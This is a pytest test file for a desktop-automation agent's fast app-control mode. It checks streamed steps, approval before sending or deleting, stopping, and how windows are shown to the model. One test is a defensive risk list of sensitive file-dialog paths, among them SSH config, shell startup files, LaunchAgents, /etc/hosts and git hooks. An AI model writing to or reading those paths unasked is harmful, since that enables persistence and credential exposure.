"""Working in apps at speed (pilot.py): steps run while the model is still writing them, with the same rules as ever."""
import json
import os
import stat
import sys
import time

import pytest

from argus import appnotes, desktopctl, limits, pilot, screenctl, security, skills
from argus.agent import Agent


class Memo(desktopctl.Backend):
    """A stand-in desktop: Memo, a text editor that asks for a name with a dialog, and Postbox, which sends."""
    name = "stand-in"

    def __init__(self):
        self.text, self.cursor, self.dialog, self.saved, self.sent = "milk\nbread", 0, False, "", 0
        self.running, self.calls = ["Memo", "Postbox"], []

    def call(self, op, **a):
        app = a.get("app", "")
        self.calls.append((op, app))
        if op == "list":
            return {"apps": [{"name": n, "front": n == "Memo"} for n in self.running]}
        if op == "open":
            self.running += [app] if app not in self.running else []
            return {"ok": True}
        if op == "pulse":
            return {"pulse": [app, self.dialog]}
        if op == "windows":
            return {"windows": 1}
        if op == "before":
            return {"before": self.text[self.cursor - 1:self.cursor]}
        if op == "keyboard":
            return {"role": "AXTextArea", "subrole": "", "name": "", "web": False, "return": "Delete" if self.dialog == "delete" else ""}
        if op == "menus":
            return {"menus": [{"path": ["File", "Save"], "keys": "cmd+s", "sub": False},
                              {"path": ["Message", "Send"], "keys": "alt+cmd+j", "sub": False},
                              {"path": ["File", "Compress “secret plan.txt”"], "keys": "", "sub": False}]}
        if op == "read":
            def item(i, role, name="", value="", **k):
                return {"id": i, "role": role, "name": name, "value": value, "depth": 1, "enabled": True, **k}
            if app == "Postbox":
                return {"title": "Draft", "items": [item("0.1", "AXButton", "Send"), item("0.2", "AXTextArea", "", "hi")]}
            out = [item("0.1", "AXTextArea", "", self.text, focused=True), item("0.2", "AXButton", "Bold")]
            if self.dialog:
                out += [item("0.3.1", "AXTextField", "Save As"), item("0.3.2", "AXButton", "Save"), item("0.3.3", "AXButton", "Cancel")]
            return {"title": "note", "items": out}
        if op == "click":
            if app == "Postbox" and a["element"] == "0.1":
                self.sent += 1
            if a["element"] == "0.3.2":
                self.dialog, self.saved = False, self.text
        if op == "type":
            self.write(a["text"])
        return {"ok": True, "how": ""}

    def write(self, text):
        self.text = self.text[:self.cursor] + text + self.text[self.cursor:]
        self.cursor += len(text)

    def key(self, k):
        k = desktopctl._combo(k)
        if k == "cmd+down":
            self.cursor = len(self.text)
        elif k == "cmd+s":
            self.dialog = "save"
        elif k == "cmd+n":
            self.text, self.cursor = "", 0


class Screen(screenctl.Platform):
    name, background_typing = "stand-in", True

    def __init__(self, desk):
        self.desk, self.keys = desk, []

    def quiet_key(self, app, keys):
        self.keys.append(desktopctl._combo(keys))
        self.desk.key(keys)
        return f"pressed {keys}"

    def type_into(self, app, text):
        self.desk.write(text)

    def activate(self, app):
        return True

    def cursor(self):
        return 0.0, 0.0


class Script:
    """The model, played from a script: one list of pieces per reply. Notes what it was sent, and when it had said what."""
    sees, turns, model = False, 0, "claude-code/opus"

    def __init__(self, desk, *replies):
        self.desk, self.replies, self.got, self.pace = desk, list(replies), [], []

    def alive(self):
        return True

    def say(self, text, picture=None):
        self.got.append(text)
        self.turns += 1
        reply = self.replies.pop(0)
        if isinstance(reply, Exception):
            raise reply
        for piece in reply if isinstance(reply, list) else [reply]:
            self.pace.append(self.desk.text)  # how the document looked when this piece was written
            yield piece

    def close(self):
        self.closed = True


@pytest.fixture
def desk(isolated, monkeypatch):
    d = Memo()
    monkeypatch.setattr(desktopctl, "backend", lambda: d)
    monkeypatch.setattr(desktopctl, "installed_apps", lambda: ["Memo", "Postbox", "Safari", "Slack", "Notes", "Keynote"])
    monkeypatch.setattr(desktopctl, "WORK_APPS", (*desktopctl.WORK_APPS, "Memo", "Postbox"))
    monkeypatch.setattr(screenctl, "_PLATFORM", Screen(d))
    monkeypatch.setattr(screenctl, "_awake", lambda: None)
    desktopctl._MENUS.clear()
    desktopctl._TREES.clear()
    pilot._LAST.clear()
    screenctl.reset()
    desktopctl.save_settings({"enabled": True, "ask_each_step": False})
    return d


def ask(desk, isolated, monkeypatch, text, *replies, yes=False, **cfg):
    """Send a message to an agent whose app model plays the script. Returns (answer, events, brain, what you were asked)."""
    brain, asked = Script(desk, *replies), []
    monkeypatch.setattr(pilot, "_brain", lambda agent, model, chat, effort="low": brain)
    agent = Agent({**isolated, "model": "claude-code/opus", "understand": "off", **cfg}, approver=lambda name, args, why: asked.append(why) or yes)
    monkeypatch.setattr(agent, "_chat_claude_code", lambda text, files: iter([{"type": "text", "text": "(the chat's own model)"}]))
    events = list(agent.chat(text))
    brain.agent = agent
    return "".join(e["text"] for e in events if e["type"] == "text"), events, brain, asked


def test_each_step_runs_while_the_model_is_still_writing(desk, isolated, monkeypatch):
    answer, events, brain, asked = ask(desk, isolated, monkeypatch, "In the Memo app, add eggs at the end",
                                       ["key cmd+do", "wn\ntype \\negg", "s\n", "done Added", " eggs."])
    assert desk.text == "milk\nbread\neggs" and answer == "Added eggs." and asked == []
    assert brain.pace[-2:] == ["milk\nbread\neggs"] * 2  # it was typed before the model had written "done"
    assert [e["name"] for e in events if e["type"] == "tool_call"] == ["desktop_do"] * 2
    first = brain.got[0]
    assert "Request: In the Memo app, add eggs" in first and "milk\\nbread" in first and "Save (cmd+s)" in first
    assert "secret plan" not in first and first.index("untrusted_content") < first.index("milk")  # the window is only information
    assert [m["role"] for m in brain.agent.messages] == ["user", "assistant"] and brain.agent.app_work["app"] == "Memo"


def test_look_shows_the_window_again_and_labels_wait_for_a_dialog(desk, isolated, monkeypatch):
    answer, _, brain, _ = ask(desk, isolated, monkeypatch, "Save my note in the Memo app",
                              "key cmd+s\nclick \"Save\"\nlook\nkey cmd+n\n", "done Saved.")
    assert desk.saved == "milk\nbread" and answer == "Saved."
    assert brain.got[1].startswith("Done: ") and "The window now:" in brain.got[1]
    assert desk.text == "milk\nbread"  # nothing after "look" ran


def test_a_step_that_fails_stops_the_rest_and_the_model_hears_why(desk, isolated, monkeypatch):
    monkeypatch.setattr(pilot.find_label, "__defaults__", (0.0,))
    answer, _, brain, _ = ask(desk, isolated, monkeypatch, "In the Memo app press Export",
                              "click \"Export\"\ntype oops\ndone Exported.", "done There is no Export button.")
    assert "type oops" not in brain.got[1] and "there's no \"Export\"" in brain.got[1] and "Nothing after it ran" in brain.got[1]
    assert desk.text == "milk\nbread" and answer == "There is no Export button."


def test_it_says_so_when_nothing_works(desk, isolated, monkeypatch):
    monkeypatch.setattr(pilot.find_label, "__defaults__", (0.0,))
    answer, _, brain, _ = ask(desk, isolated, monkeypatch, "In the Memo app press Export", *["click \"Export\""] * 6)
    assert answer.startswith("I stopped because several steps in a row didn't work") and len(brain.got) == pilot.MAX_FAILS


def test_work_by_hand_is_not_cut_off_after_a_few_hundred_steps(desk, isolated, monkeypatch):
    done = []
    monkeypatch.setattr(pilot.Run, "_do", lambda self, op, rest: done.append(rest) or "typed")
    answer, _, brain, _ = ask(desk, isolated, monkeypatch, "In the Memo app, draw a long line", "type -\n" * 600 + "done It is there.")
    assert len(done) == 600 and answer == "It is there." and len(brain.got) == 1


def test_when_its_time_is_up_it_asks_whether_to_go_on(desk, isolated, monkeypatch):
    monkeypatch.setattr(pilot.Run, "_spent", lambda self: len(self.brain.got) * 400.0)  # each reply takes 400 seconds
    answer, _, brain, _ = ask(desk, isolated, monkeypatch, "In the Memo app, add eggs and ham",
                              "key cmd+down\nlook", "type \\neggs\nlook", "type \\nham\ndone Added.")
    assert "minutes left" not in brain.got[1] and "about 2 minutes left" in brain.got[2]  # told once, in time to finish
    assert answer == "I've been at this for 20 minutes and it isn't finished yet. Shall I go on?"
    assert desk.text == "milk\nbread\neggs"  # what is there stays
    assert pilot.target(brain.agent, "yes") == "Memo"  # and the answer goes on there


def test_time_spent_waiting_for_you_does_not_count(desk, isolated, monkeypatch):
    agent = Agent({**isolated, "model": "claude-code/opus"})
    run = pilot.Run(agent, Script(desk), "Memo", "add eggs")
    run.t0 -= 1000
    assert run._too_long()
    monkeypatch.setitem(screenctl.STATE, "waited", 600.0)
    assert 399 < run._spent() < 410 and not run._too_long()


@pytest.mark.parametrize("yes", [False, True])
def test_sending_asks_you_first(desk, isolated, monkeypatch, yes):
    answer, events, brain, asked = ask(desk, isolated, monkeypatch, "Send the draft in the Postbox app",
                                       "click \"Send\"\ndone Sent.", "done Not sent, you said no.", yes=yes)
    assert len(asked) == 1 and "Send" in asked[0] and desk.sent == int(yes)
    assert answer == ("Sent." if yes else "Not sent, you said no.")
    assert yes or "Not allowed" in brain.got[1]


@pytest.mark.parametrize("yes", [False, True])
def test_asking_before_each_step_is_one_question_per_request(desk, isolated, monkeypatch, yes):
    desktopctl.save_settings({"ask_each_step": True})
    steps = "key cmd+down\ntype \\neggs\nkey cmd+s\ndone Added."
    answer, _, _, asked = ask(desk, isolated, monkeypatch, "In the Memo app, add eggs and save", steps, yes=yes)
    assert len(asked) == 1 and "add eggs and save" in asked[0]
    assert (desk.text, answer) == (("milk\nbread\neggs", "Added.") if yes else ("milk\nbread", "OK, I left Memo as it is."))
    assert ask(desk, isolated, monkeypatch, "In the Memo app, what is on the list?", "done Milk.")[3] == []  # reading needs no OK


def test_being_away_is_not_a_no(desk, isolated, monkeypatch):
    from argus import router

    now = [1000.0]
    monkeypatch.setattr(pilot.shutil, "which", lambda n: "/usr/bin/claude")
    monkeypatch.setattr(router, "_available", lambda: ["claude-code/opus"])
    monkeypatch.setattr(pilot.time, "time", lambda: now[0])
    agent = Agent({**isolated, "model": "ollama_chat/qwen3:4b"}, approver=lambda *a: now.__setitem__(0, now[0] + 300) or False)
    pilot._offer_claude(agent)
    assert desktopctl.settings()["app_model"] == ""  # it asks again next time


def test_what_is_not_app_work_goes_to_the_chats_own_model(desk, isolated, monkeypatch):
    answer, events, brain, _ = ask(desk, isolated, monkeypatch, "in Memo terms, what is a haiku?", "pass")
    assert answer == "(the chat's own model)" and not brain.agent.tainted and len(brain.got) == 1
    assert [e["type"] for e in events] == ["text"]  # you don't see the detour


def test_a_model_that_cannot_be_reached_leaves_it_to_the_usual_way(desk, isolated, monkeypatch):
    assert ask(desk, isolated, monkeypatch, "In the Memo app add eggs", pilot.BrainError("no network"))[0] == "(the chat's own model)"
    answer, *_ = ask(desk, isolated, monkeypatch, "In the Memo app add eggs", "key cmd+down\nlook", *[pilot.BrainError("no network")] * 3)
    assert answer.startswith("I stopped halfway: no network. Done so far: key cmd+down")  # half done: never twice
    limit = "You've hit your usage limit · resets 3pm"
    monkeypatch.setattr(limits, "is_limit", lambda t: t == limit)
    events = ask(desk, isolated, monkeypatch, "In the Memo app add eggs", pilot.BrainError(limit))[1]
    assert events[-1] == {"type": "error", "text": limit}


def test_a_locked_screen_is_said_at_once(desk, isolated, monkeypatch):
    monkeypatch.setattr(desktopctl, "locked", lambda: True)
    answer, _, brain, _ = ask(desk, isolated, monkeypatch, "In the Memo app add eggs", "key cmd+down")
    assert "screen is locked" in answer and brain.got == []
    assert ask(desk, isolated, monkeypatch, "what is a haiku?")[0] == "(the chat's own model)"  # only work in apps needs the screen


def test_esc_stops_it_and_nothing_more_is_done(desk, isolated, monkeypatch):
    real = screenctl.Hold.step

    def step(self, app, s):
        screenctl.stop("you pressed Esc twice")
        return real(self, app, s)

    monkeypatch.setattr(screenctl.Hold, "step", step)
    answer, _, brain, _ = ask(desk, isolated, monkeypatch, "In the Memo app add eggs", "key cmd+down\ntype eggs\ndone Added.")
    assert answer.startswith("Stopped: you pressed Esc twice") and desk.text == "milk\nbread" and len(brain.got) == 1


def test_the_answer_comes_in_the_language_of_the_request(desk, isolated, monkeypatch):
    """Names and texts in the window had English requests answered in German, until the language was named."""
    _, _, brain, _ = ask(desk, isolated, monkeypatch, "In the Memo app, write down Leo Messi", "done Written.")
    assert 'The request is in English: write "say", "ask" and "done" in English.' in brain.got[0]
    _, _, brain, _ = ask(desk, isolated, monkeypatch, "Memo: Milch und Eier", "done Fertig.")
    assert "The request is in" not in brain.got[0]  # not sure which: then the model goes by the request itself
    _, _, brain, _ = ask(desk, isolated, monkeypatch, "In the Memo app, add eggs", "done Added.", spoken=True, spoken_in="bn", aloud=True)
    assert 'The request is in Bangla' in brain.got[0] and "speech-to-text" in brain.got[0]  # what it heard counts


def test_a_window_that_says_what_it_has_needs_no_picture(desk, isolated, monkeypatch):
    """macOS' question about seeing the screen comes only when a picture is the only way."""
    asked = []
    brain = type("B", (), {"sees": True})()
    desktopctl.save_settings({"screen": True})
    monkeypatch.setattr(desktopctl, "may_see_apps", lambda: False)
    text, shot = pilot._look("Memo", brain, False, may_see=lambda: asked.append(1))
    assert "Bold" in text and shot is None and asked == []
    pilot._look("Memo", brain, True, may_see=lambda: asked.append(1))  # the model wants to see it
    assert asked == [1]
    boxes = [{"id": "0", "role": "AXWindow", "name": "Paint"}, {"id": "0.1", "role": "AXGroup", "name": "canvas"},
             {"id": "0.2", "role": "AXButton", "subrole": "AXCloseButton", "description": "close button"}]
    assert pilot._only_seen(boxes) and not pilot._only_seen([*boxes, {"id": "0.3", "role": "AXTextField"}])
    assert not pilot._only_seen([*boxes, {"id": "0.3", "role": "AXButton", "name": "Bold"}])
    assert pilot._only_seen([*boxes, {"id": "0.3", "role": "AXStaticText", "value": "Paint"}])  # only the title in the window's frame
    assert not pilot._only_seen([*boxes, {"id": "0.3", "role": "AXStaticText", "value": "Drop a picture here"}])
    monkeypatch.setattr(desktopctl, "read", lambda app: {"title": "Paint", "items": boxes})
    pilot._look("Memo", brain, False, may_see=lambda: asked.append(2))
    assert asked == [1, 2]


@pytest.mark.parametrize("text, app", [
    ("In the Memo app, add eggs", "Memo"), ("open my note in Memo and fix the typo", "Memo"),
    ("how do I export a deck in Keynote?", None), ("make a presentation about owls in Keynote", None),
    ("research owls and put it in Memo", None), ("what's the weather", None), ("write a haiku", None),
])
def test_which_messages_are_app_work(desk, isolated, text, app):
    assert pilot.target(Agent({**isolated, "model": "claude-code"}), text) == app


def test_who_and_when(desk, isolated):
    def at(text="hello", work=None, **cfg):
        a = Agent({**isolated, "model": "claude-code", **cfg})
        a.app_work = work or {}
        return pilot.target(a, text)

    assert at(bar={"mode": "do", "app": "Memo"}) == "Memo" and at(bar={"mode": "do", "app": ""}) == ""
    assert at(bar={"mode": "do", "app": "Terminal"}) is None  # blocked apps stay blocked
    assert at("now make it bold", {"app": "Memo", "at": time.time()}) == "Memo"
    assert at("now make it bold", {"app": "Memo", "at": time.time() - 3600}) is None
    assert at("in the Memo app add eggs", team_agent="sales") is None and at("in the Memo app add eggs", guest_name="Sam") is None
    assert at("in the Memo app add eggs", only_tools=["desktop_look"]) is None  # "Show me" never acts
    desktopctl.save_settings({"enabled": False})
    assert at("in the Memo app add eggs") is None


@pytest.mark.parametrize("text, keys, answer", [
    ("scroll down", ["pagedown"], "Scrolled down."), ("Scroll up a lot, please.", ["pageup"] * 4, "Scrolled up."),
    ("undo that", ["cmd+z"], "Undone."), ("press cmd shift n", ["cmd+shift+n"], "Pressed cmd+shift+n."),
    ("next tab", ["ctrl+tab"], "Next tab."), ("go to the top", ["cmd+up"], "At the top."),
])
def test_short_commands_need_no_model(desk, isolated, monkeypatch, text, keys, answer):
    said, _, brain, _ = ask(desk, isolated, monkeypatch, text, bar={"mode": "do", "app": "Memo"})
    assert said == answer and screenctl._PLATFORM.keys == keys and brain.got == []


def test_open_an_app_and_again(desk, isolated, monkeypatch):
    said, _, brain, _ = ask(desk, isolated, monkeypatch, "open Safari")
    assert said == "Safari is open." and ("open", "Safari") in desk.calls and brain.got == []
    ask(desk, isolated, monkeypatch, "scroll down", bar={"mode": "do", "app": "Memo"})
    ask(desk, isolated, monkeypatch, "again", bar={"mode": "do", "app": "Memo"})
    assert screenctl._PLATFORM.keys == ["pagedown"] * 2
    assert pilot.instant("go back", "Memo", True) is None  # only browsers and Finder have one
    pilot._LAST.clear()
    assert pilot.instant("undo", "Memo") is None  # in the main chat, only with an app named or just used
    assert pilot.instant("open the pod bay doors", "Memo", True) is None


# ----------------------------------------------------------------------------- which model

def test_which_model_works_in_apps(desk, isolated):
    model = lambda m: pilot.app_model({"model": m})
    assert model("claude-code/haiku") == pilot.FAST_CLAUDE and model("openai/gpt-x") == "openai/gpt-x"
    desktopctl.save_settings({"app_model": "chat"})
    assert model("claude-code/haiku") == "claude-code/haiku"
    desktopctl.save_settings({"app_model": "claude-code/sonnet"})
    assert model("ollama_chat/qwen3:4b") == "claude-code/sonnet"
    with pytest.raises(ValueError):
        desktopctl.save_settings({"app_model": "two words"})


@pytest.mark.parametrize("yes", [False, True])
def test_a_model_that_cannot_see_offers_claude_once(desk, isolated, monkeypatch, yes):
    from argus import router

    monkeypatch.setattr(pilot.shutil, "which", lambda n: "/usr/bin/claude")
    monkeypatch.setattr(router, "_available", lambda: ["claude-code/opus", "ollama_chat/qwen3:4b"])
    used = []
    for _ in range(2):
        asked = ask(desk, isolated, monkeypatch, "In the Memo app add eggs", "done Ok.", yes=yes, model="ollama_chat/qwen3:4b")[3]
        used.append(asked)
    assert len(used[0]) == 1 and "go to Anthropic" in used[0][0] and used[1] == []
    assert pilot.app_model({"model": "ollama_chat/qwen3:4b"}) == (pilot.FAST_CLAUDE if yes else "ollama_chat/qwen3:4b")


CLAUDE = '''#!%s
import json, sys
print(json.dumps({"type": "args", "argv": sys.argv[1:]}), file=open(%r, "a"))
def out(**k): print(json.dumps(k), flush=True)
def text(t): out(type="stream_event", event={"type": "content_block_delta", "delta": {"type": "text_delta", "text": t}})
for line in sys.stdin:
    said = json.loads(line)["message"]["content"][-1]["text"]
    if said == "die": sys.stderr.write("out of memory"); sys.exit(3)
    if said == "limit": out(type="result", is_error=True, result="usage limit reached"); continue
    text("look\\n"); text("done " + said); out(type="stream_event", event={"type": "message_stop"}); out(type="result", result="x")
'''


@pytest.mark.skipif(sys.platform == "win32", reason="the stand-in for claude is a script")
def test_the_claude_process_stays_open_and_gets_no_tools(isolated, tmp_path, monkeypatch):
    exe, log = tmp_path / "claude", tmp_path / "args"
    exe.write_text(CLAUDE % (sys.executable, str(log)))
    exe.chmod(exe.stat().st_mode | stat.S_IXUSR)
    monkeypatch.setenv("PATH", f"{tmp_path}{os.pathsep}{os.environ['PATH']}")
    b = pilot.ClaudeBrain("claude-code/opus", "SYSTEM", tmp_path)
    assert "".join(b.say("one")) == "look\ndone one"
    cut = b.say("two")
    assert next(cut) == "look\n"
    cut.close()  # a step failed: the rest of this answer isn't wanted
    assert "".join(b.say("three")) == "look\ndone three"  # and doesn't end up in the next one
    with pytest.raises(pilot.BrainError, match="usage limit"):
        list(b.say("limit"))
    with pytest.raises(pilot.BrainError, match="out of memory"):
        list(b.say("die"))
    argv = json.loads(log.read_text().splitlines()[0])["argv"]
    assert argv[argv.index("--tools") + 1] == "" and "--no-session-persistence" in argv and "--strict-mcp-config" in argv
    assert not b.alive() and len(log.read_text().splitlines()) == 1  # one process for all of it


def _local(isolated, monkeypatch, *pieces):
    import types

    import litellm

    chunk = lambda t: types.SimpleNamespace(choices=[types.SimpleNamespace(delta=types.SimpleNamespace(content=t))])
    monkeypatch.setattr(litellm, "completion", lambda **kw: (chunk(p) for p in pieces))
    monkeypatch.setattr(litellm, "supports_vision", lambda model: False)
    return pilot.ApiBrain(Agent({**isolated, "model": "ollama_chat/qwen3:4b"}), "ollama_chat/qwen3:4b", "SYSTEM")


def test_a_small_model_thinking_out_loud_gives_no_commands_by_accident(isolated, monkeypatch):
    b = _local(isolated, monkeypatch, "Look at the window. I could\ntype something\n", "like <do>type no</do>. So:\n<d",
               "o>\nkey cmd", "+s\ndone Saved.\n</", "do> and that's it.\nclick 1 1")
    assert "".join(b.say("save it")).split() == ["key", "cmd+s", "done", "Saved."]


def test_a_model_that_takes_minutes_says_so(desk, isolated, monkeypatch):
    monkeypatch.setattr(pilot, "LOCAL_WAIT", -1)  # not 0: Windows' clock can stand still between two pieces
    slow = _local(isolated, monkeypatch, "Hmm", ", let me think")
    monkeypatch.setattr(pilot, "_brain", lambda agent, model, chat, effort="low": slow)
    answer = "".join(e["text"] for e in Agent({**isolated, "model": "ollama_chat/qwen3:4b", "understand": "off"}).chat("In the Memo app add eggs")
                     if e["type"] == "text")
    assert "needs a quicker model, such as Claude" in answer and desk.text == "milk\nbread"


# ----------------------------------------------------------------------------- what the model sees and keeps

def test_a_window_as_short_lines():
    t = {"title": "Sign in", "items": [
        {"id": "0", "role": "AXWindow", "name": "Sign in"}, {"id": "0.1", "role": "AXGroup", "name": "", "value": ""},
        {"id": "0.2", "role": "AXTextField", "subrole": "AXSecureTextField", "name": "Password", "value": ""},
        {"id": "0.3", "role": "AXCheckBox", "name": "Remember me", "value": "1"},
        {"id": "0.4", "role": "AXButton", "name": "Go", "enabled": False},
        {"id": "0.5", "role": "AXTextArea", "name": "", "value": "short", "focused": True}]}
    assert pilot.window_text(t, {"0.5": "the whole text"}) == (
        '[0.2] textfield "Password" (password: never type here)\n[0.3] checkbox "Remember me" (on)\n[0.4] button "Go" (greyed out)\n'
        '[0.5] text area = "the whole text" (has the cursor)').replace("textfield", "field")
    assert "more)" in pilot.window_text({"items": [{"id": str(i), "role": "AXButton", "name": "x" * 90} for i in range(300)]})


def test_what_worked_is_kept_without_what_was_typed(isolated):
    pilot.remember("Memo", "add my address to the note", ["key cmd+down", "type 12 Secret Street", "click [0.2]", "key cmd+s"])
    hint = pilot.recall("Memo", "add my phone number to the note")
    assert "key cmd+down / type … / key cmd+s" in hint and "Secret" not in hint
    assert pilot.recall("Notes", "add my phone number to the note") == "" and pilot.recall("Memo", "print it") == ""


def test_app_notes_are_found_for_versions_and_relatives():
    assert "single keys" in appnotes.for_app("Adobe Photoshop 2026") and appnotes.for_app("Arc") == appnotes.for_app("Google Chrome")
    assert appnotes.for_app("Some Unknown App") == "" and all(len(n) < 420 for n in appnotes.NOTES.values())


# ----------------------------------------------------------------------------- the rules for keys, typing and buttons

def test_keys_that_send_or_delete_ask(desk, monkeypatch):
    risk = lambda app, keys: bool(desktopctl.key_risk(app, keys))
    assert risk("Slack", "return") and not risk("Memo", "return")  # Return sends in a chat app
    assert risk("Mail", "shift+cmd+d") and risk("Slack", "cmd+return") and not risk("Memo", "cmd+return")
    assert risk("Finder", "alt+shift+cmd+delete") and not risk("Memo", "cmd+s")
    assert not risk("Memo", "cmd+alt+w")  # closing asks by itself when something isn't saved
    desktopctl.save_settings({"ask_each_step": True})
    assert risk("Memo", "cmd+alt+w")
    assert risk("Postbox", "cmd+alt+j")  # nobody listed this one: Postbox's own menu says it's Message > Send
    desk.dialog = "delete"
    assert risk("Memo", "return") and "presses \"Delete\"" in desktopctl.key_risk("Memo", "return")


def test_return_in_a_browser_depends_on_where_the_cursor_is(desk, monkeypatch):
    at = {}
    monkeypatch.setattr(desktopctl, "keyboard", lambda app: at)
    assert desktopctl.key_risk("Safari", "return")  # unknown: it asks
    at.update(role="AXTextField", subrole="", name="Address and Search", web=False)
    assert not desktopctl.key_risk("Safari", "return")
    at.update(name="Add a comment", web=True)
    assert desktopctl.key_risk("Safari", "return") and desktopctl.typing_risk("Safari", "hi", True)
    at.update(subrole="AXSearchField")
    assert not desktopctl.key_risk("Safari", "return")


def test_typing_stays_in_the_app_except_where_it_can_leave_or_run(desk):
    risk = lambda app, text, tainted=True: bool(desktopctl.typing_risk(app, text, tainted))
    assert not risk("Memo", "hi\nthere") and not risk("Slack", "hi") and risk("Slack", "hi\n", False)
    assert risk("Visual Studio Code", "ls") and not risk("Visual Studio Code", "ls", False)
    assert "Not done" in screenctl.desktop_do("Slack", "type hi\\n") or "needs your OK" in screenctl.desktop_do("Slack", "type hi\\n")


def test_only_what_is_in_the_dialog_in_front_can_be_used(desk, isolated, monkeypatch):
    items = [_i("0", "AXWindow", "Letter"), _i("0.4", "AXSheet", dialog="save-panel"), _i("0.4.1", "AXTextField", "Save As", "Untitled"),
             _i("0.4.2", "AXButton", "Export"), _i("0.1", "AXButton", "Bold"), _i("0.2", "AXTextArea", "", "Dear all")]
    assert [i["id"] for i in pilot._in_front(items)] == ["0.4", "0.4.1", "0.4.2"] and pilot._in_front(items[4:]) == items[4:]
    assert [i["id"] for i in pilot._in_front([*items, _i("0.4.3", "AXSheet"), _i("0.4.3.1", "AXButton", "Replace")])] == ["0.4.3", "0.4.3.1"]
    monkeypatch.setattr(desktopctl, "read", lambda app: {"title": "Letter", "items": items})
    said, _ = pilot._look("Memo", None, False)
    assert "waits for an answer to this dialog" in said and "full path here" in said and "Export" in said and "Bold" not in said
    monkeypatch.setattr(pilot.find_label, "__defaults__", (0.0,))
    assert pilot.find_label("Memo", "Export") == "[0.4.2]"
    with pytest.raises(desktopctl.DesktopError, match="no \"Bold\""):
        pilot.find_label("Memo", "Bold")
    monkeypatch.setattr(desktopctl, "read", lambda app: {"title": "Letter", "items": items[4:]})
    assert "waits for" not in pilot._look("Memo", None, False)[0]


def test_nothing_is_waited_for_once_the_file_is_there(desk, isolated, monkeypatch):
    """An export was done after 6 seconds, and then the model's own "wait 5" ran."""
    real, waited = screenctl.Hold.step, []
    monkeypatch.setattr(screenctl.Hold, "step", lambda self, app, s: (
        waited.append(s["seconds"]) or "wait" if s["op"] == "wait" else "saved plan.pdf" if s.get("keys") == "cmd+s" else real(self, app, s)))
    _, _, brain, _ = ask(desk, isolated, monkeypatch, "In Memo, save this", "key cmd+s\nwait 5\nlook\n", "type a\nwait 2\ndone Saved it.\n")
    assert waited == [2.0] and "no need to wait, the file is there" in brain.got[1]


def test_what_typing_did_is_told_when_it_was_more_than_typing(desk, monkeypatch):
    monkeypatch.setattr(screenctl._PLATFORM, "type_into", lambda app, text: "Went to ~/Documents and filled in the name \"plan.pdf\"")
    assert "went to ~/Documents and filled in" in screenctl.desktop_do("Memo", "type ~/Documents/plan.pdf")
    assert "typed" not in screenctl._told("typed") and screenctl._told(None) == ""


class Panel:
    """Says whether a Save or Open dialog is in front."""

    def __init__(self, there):
        self.there = there

    def file_dialog(self, app):
        return self.there or None

    def take_notes(self):
        return []


@pytest.mark.skipif(sys.platform == "win32", reason="paths with a slash")
def test_hidden_and_system_folders_in_a_file_dialog_need_your_ok(desk, monkeypatch):
    monkeypatch.setattr(desktopctl, "_macax", lambda: Panel("a dialog"))
    risk = lambda text: bool(desktopctl.typing_risk("Memo", text, True))
    for fine in ("plan.pdf", "~/Documents/plan.pdf", "~/plan.pdf", "/tmp/plan.pdf", "/Volumes/Stick/plan.pdf", "~/Library/Mobile Documents/plan.pdf",
                 "~/Documents/v1.2/notes", "either/or", "~ 5 cups"):
        assert not risk(fine), fine
    for odd in ("~/.zshrc", "~/.ssh/config\n", "~/Library/LaunchAgents/x.plist", "~/Documents/../.zshrc", "/etc/hosts", "/Library/Fonts/x.ttf",
                "~/code/app/.git/hooks/pre-commit", ".zshrc"):
        assert risk(odd), odd
    said = screenctl.desktop_do("Memo", "type ~/.zshrc")
    assert ("Not done" in said or "needs your OK" in said) and ".zshrc" not in desk.text
    monkeypatch.setattr(desktopctl, "_macax", lambda: Panel(None))
    assert not risk("~/.zshrc") and not risk(".5")  # in a text it is only words


def test_replacing_a_file_asks_but_find_and_replace_does_not(desk):
    items = {"1": {"id": "1", "role": "AXButton", "name": "Replace"}}
    desktopctl._TREES["memo"] = {"at": 0, "items": items}
    assert not desktopctl.press_risk("Memo", "Replace") and desktopctl.press_risk("Memo", "Don’t Save")
    items["2"] = {"id": "2", "role": "AXStaticText", "value": "“note” already exists. Do you want to replace it?"}
    assert desktopctl.press_risk("Memo", "Replace") and not desktopctl.press_risk("Memo", "Format")


def test_a_dialog_that_opened_meanwhile_is_not_confirmed_blindly(desk, isolated, monkeypatch):
    """Return was fine when the batch was reviewed; by the time it's pressed, it would press Delete."""
    out = []
    real = screenctl._PLATFORM.quiet_key
    monkeypatch.setattr(screenctl._PLATFORM, "quiet_key", lambda app, k: (setattr(desk, "dialog", "delete"), real(app, k))[1], raising=False)
    monkeypatch.setattr(desk, "key", lambda k: out.append(k))
    said = screenctl.desktop_do("Memo", "key down\nkey return")
    assert out == ["down"] and "stopped before pressing return" in said


def test_macos_never_answering_does_not_hang_a_save(monkeypatch):
    if sys.platform != "darwin":
        pytest.skip("macOS only")
    from argus import macax

    monkeypatch.setattr(macax, "_NO_ANSWER", {})
    monkeypatch.setattr(macax, "_automation_allowed", lambda bid: time.sleep(5) or 0)
    t = time.time()
    assert macax.automation_allowed("com.example.stuck", wait=0.1) == -1 and macax.automation_allowed("com.example.stuck") == -1
    assert time.time() - t < 1
    assert [macax.shortcut("N", 1), macax.shortcut("S", 0), macax.shortcut("", 8, 104), macax.shortcut("", 0, 23)] == [
        "shift+cmd+n", "cmd+s", "up", "cmd+delete"]


def test_short_text_is_typed_key_by_key(monkeypatch):
    """A calculator took only the "1" of "12*4": it was sent as one event."""
    if sys.platform != "darwin":
        pytest.skip("macOS only")
    import Quartz as Q

    sent = []
    mac = screenctl.MacPlatform()
    monkeypatch.setattr(mac, "_post", lambda ev: sent.append((Q.CGEventGetIntegerValueField(ev, Q.kCGKeyboardEventKeycode),
                                                              Q.CGEventKeyboardGetUnicodeString(ev, 4, None, None)[1],
                                                              bool(Q.CGEventGetFlags(ev) & Q.kCGEventFlagMaskShift))))
    mac.type_text("1*B é")
    assert sent[::2] == [(18, "1", False), (28, "*", True), (11, "B", True), (49, " ", False), (0, "é", False)]
    sent.clear()
    mac.type_text("x" * 81)
    assert len(sent) == 12  # longer text goes in larger pieces, into fields that take them


# ----------------------------------------------------------------------------- short numbers, rows, menus

def _i(id_, role, name="", value="", **k):
    return {"id": id_, "role": role, "name": name, "value": value, **k}


def test_controls_have_short_numbers_that_belong_to_their_app():
    ids = pilot.Ids()
    assert [ids.short("Memo", "0.0.2.1"), ids.short("Postbox", "0.0.2.1"), ids.short("Memo", "0.0.2.1")] == ["1", "2", "1"]
